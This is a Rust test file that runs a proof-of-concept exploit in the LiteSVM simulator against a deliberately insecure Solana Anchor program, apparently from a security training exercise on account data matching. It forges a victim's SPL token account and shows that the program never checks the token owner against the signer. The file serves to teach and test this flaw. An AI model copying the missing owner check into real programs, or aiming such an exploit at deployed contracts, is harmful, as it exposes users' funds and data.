use litesvm::LiteSVM;
use solana_account::Account;
use solana_address::Address;
use solana_instruction::{AccountMeta, Instruction};
use solana_keypair::Keypair;
use solana_signer::Signer;
use solana_transaction::Transaction;
use std::str::FromStr;

#[test]
fn test_account_data_matching_exploit() {
    let mut svm = LiteSVM::new();
     
    // Reads the .so file from path
    let program_bytes = std::fs::read(
    "../programs/1-account-data-matching/insecure/target/deploy/account_data_matching_insecure.so",
)
.expect("Failed to read .so file from disk");

    // Program id is derived from vulnerable program declare_id!
    let program_id = Address::from_str("Fg6PaFpoGXkYsidMpWTK6W2BeZ7FEfcYkg476zPFsLnS").unwrap();
    // bpf loader is the program account owner that says data field is compiled machine code
    // rather than user data
    let bpf_loader_v2 = Address::from_str("BPFLoader2111111111111111111111111111111111").unwrap();

    // First svm.set_account (The Code)
    // set_account is from liteSVM; accounts just display, but pair with an address and now Account associates with an address
    // Places the compiled .so binary at program_id executable: true, owned by BPFLoader2
    // Without this, Solana wouldn't know what smart contract code to run when invoked
    svm.set_account(
        program_id,
        Account {
            lamports: 1_000_000_000,
            data: program_bytes,
            owner: bpf_loader_v2,
            executable: true,
            rent_epoch: 0,
        },
    )
    .expect("Failed to load program account into LiteSVM");
    
    // Generate keypairs and token mint as well as an address of 
    // where the victims token account will live on the ledger
    let attacker = Keypair::new();
    let victim = Keypair::new();
    let mint = Address::new_unique();
    let victim_token_account = Address::new_unique();

    svm.airdrop(&attacker.pubkey(), 1_000_000_000).unwrap();

    // 165 byte binary layout. spl_token::state::Account
    // Instead of deploying the SPL Token program and sending 
    //  transactions, we pack those exact bytes directly into memory
    let mut token_data = vec![0u8; 165];
    //When the target program calls SplTokenAccount::unpack(...), it checks if slice is 165 bytes long
    token_data[0..32].copy_from_slice(mint.as_ref());
    token_data[32..64].copy_from_slice(victim.pubkey().as_ref());
    // Store the token amount as a 64-bit unsigned integer in little-endian byte order
    //Byte 108 is the AccountState enum byte
    // (0 = Uninitialized, 1 = Initialized, 2 = Frozen). This is told to SplTokenAccount::unpack()
    token_data[64..72].copy_from_slice(&1_000_000u64.to_le_bytes());
    token_data[108] = 1;

    // parse the mainnet/devnet public key of the SPL Token program into an address
    let spl_token_program_id =
        Address::from_str("TokenkegQfeZyiNwAJbNbGKPFXCWuBvf9Ss623VQ5DA").unwrap();

    // Second svm.set_account(The State)
    // Write the forged SPL Token account into LiteSVM's ledger at the victim_token_account address
    //victim is a data account, not a wallet
    // Places the victim's 165-byte SPL Token account at victim_token_account
    // Without this: victim_token_account wouldn't live in the ledger and would have 0 bytes of data to unpack
    svm.set_account(
        victim_token_account,
        Account {
            lamports: 1_000_000_000,
            data: token_data,
            owner: spl_token_program_id,
            executable: false,
            rent_epoch: 0,
        },
    )
    .expect("Failed to inject victim SPL token account");

    // attacker is_signer is set to true; victim is just a data account token account not a wallet
    // token accounts don't have private keys
    // Bug: The program verifies attacker signed as authority, but never checks the victims
    //       internal owner field actually matches attacker.pubkey()
    let accounts = vec![
        AccountMeta::new_readonly(victim_token_account, false),
        AccountMeta::new_readonly(attacker.pubkey(), true),
    ];

    // First 8 bytes of sha256("global:log_message")
    // This is how anchor points to the fn
    let discriminator = vec![0x94, 0x04, 0x2c, 0x22, 0xca, 0x05, 0x53, 0x73];

    // Packages the target program address, the ordered account list, and the 8-byte
    // Instruction selector into a single Solana instruction.
    let instruction = Instruction {
        program_id,
        accounts,
        data: discriminator,
    };


    // Fetch the current simulated blockhash from LiteSVM
    let blockhash = svm.latest_blockhash();
    // Assemble and sign transaction
    // &[instruction]: The list of instructions to execute atomically; the single log_message
    // Some&(attacker.pubkey()) as the fee payer
    // &[&attacker]: Provides attacker public key to sign the transaction
    let tx = Transaction::new_signed_with_payer(
        &[instruction],
        Some(&attacker.pubkey()),
        &[&attacker],
        blockhash,
    );

    // submit the tx to the LiteSVM runtime; verifies signatures, loads the accounts, runs .so
    let result = svm.send_transaction(tx);
    assert!(
        result.is_ok(),
        "Exploit failed: transaction was rejected with {:?}",
        result.err()
    );

    //extracts the msg!(...) output emmitted by the on-chain program and prints it
    let logs = result.unwrap().logs;
    println!("Transaction Logs:\n{:#?}", logs);

    // Proves the vuln succeeded
    let expected_log = "Program log: Your account balance is: 1000000";
    assert!(
        logs.iter().any(|log| log.contains(expected_log)),
        "Expected log '{}' not found in logs: {:?}",
        expected_log,
        logs
    );

}

// Run: cargo test --test challenge_1_data_matching -- --nocapture
